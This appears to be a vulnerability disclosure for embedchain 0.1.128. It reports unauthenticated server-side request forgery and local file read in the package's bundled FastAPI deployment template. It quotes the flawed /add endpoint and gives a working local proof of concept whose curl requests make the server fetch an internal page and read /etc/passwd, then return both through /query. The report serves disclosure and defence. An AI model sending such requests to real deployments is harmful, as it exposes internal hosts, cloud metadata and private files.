target: https://pypi.org/project/embedchain/0.1.128/
version: 0.1.128

embedchain 0.1.128 was discovered to contain unauthenticated server-side request forgery and local
file read via the deployment templates shipped in the wheel. The package carries ready-to-deploy
FastAPI applications under `embedchain/deployment/{modal.com,fly.io,render.com}/app.py`; the
`modal.com` template mounts `/add`, `/query` and `/chat` straight onto `embedchain.App` with no
authentication, no origin restriction and no allow-list on the ingested source
(`embedchain/deployment/modal.com/app.py:31-51`). `/add` therefore fetches arbitrary URLs
(`data_type: "web_page"` — cloud metadata, internal-only hosts) and reads arbitrary local files
(`data_type: "text_file"`, i.e. `/etc/passwd`), and the fetched content is embedded and returned by
`/query`, so the issue is not blind.

Affected code (embedchain/deployment/modal.com/app.py:31-51 add):
    web_app = FastAPI()
    embedchain_app = App(name="embedchain-modal-app")

    @web_app.post("/add")
    async def add(
        source: str = Body(..., description="Source to be added"),
        data_type: str | None = Body(None, description="Type of the data source"),
    ):
        ...
        if source and data_type:
            embedchain_app.add(source, data_type)   # no auth, no source validation

POC:
```
# deployment template, used verbatim from the installed wheel
cp -r "$(python -c 'import embedchain,os;print(os.path.dirname(embedchain.__file__))')/deployment/modal.com" /tmp/poc

# internal-only page, served for the duration of the test
mkdir -p /tmp/victim && echo 'INTERNAL-ONLY-MARKER-42' > /tmp/victim/secret.html
(cd /tmp/victim && python -m http.server 9300 --bind 127.0.0.1 > access.log 2>&1 &)

# the template needs an embedding model; point it at any OpenAI-compatible endpoint
# (a real OPENAI_API_KEY with the default api.openai.com base also works)
export OPENAI_API_KEY=sk-not-a-real-key
export OPENAI_API_BASE=http://127.0.0.1:9200/v1
(cd /tmp/poc && uvicorn app:web_app --host 127.0.0.1 --port 8010 > template.log 2>&1 &)
sleep 8

curl -X POST http://127.0.0.1:8010/add -H 'Content-Type: application/json' \
  -d '{"source":"http://127.0.0.1:9300/secret.html","data_type":"web_page"}'

curl -X POST http://127.0.0.1:8010/add -H 'Content-Type: application/json' \
  -d '{"source":"/etc/passwd","data_type":"text_file"}'

curl -X POST http://127.0.0.1:8010/query -H 'Content-Type: application/json' \
  -d '"what does the document say?"'
```

Both `/add` calls answer 200; the internal server logs `GET /secret.html 200`, i.e. the deployment
process fetched a host the client cannot reach, and it also read `/etc/passwd` from its own
filesystem. The `/query` answer then contains both `INTERNAL-ONLY-MARKER-42` and `root:x:0:0:root`,
so the ingested bytes can be read back out. `data_type` values are `"web_page"` and `"text_file"`
(`"file"` raises `ValueError: Cant find the loader for DataType.CUSTOM`), and `/query` is declared as
`question: str = Body(...)`, so its body is a bare JSON string. CVE-2024-23731 and CVE-2024-23732 are
library-level loader bugs (`yaml.load`, ReDoS) in code that these unauthenticated endpoints feed; this
report covers the deployment apps themselves, which ship inside the published wheel.
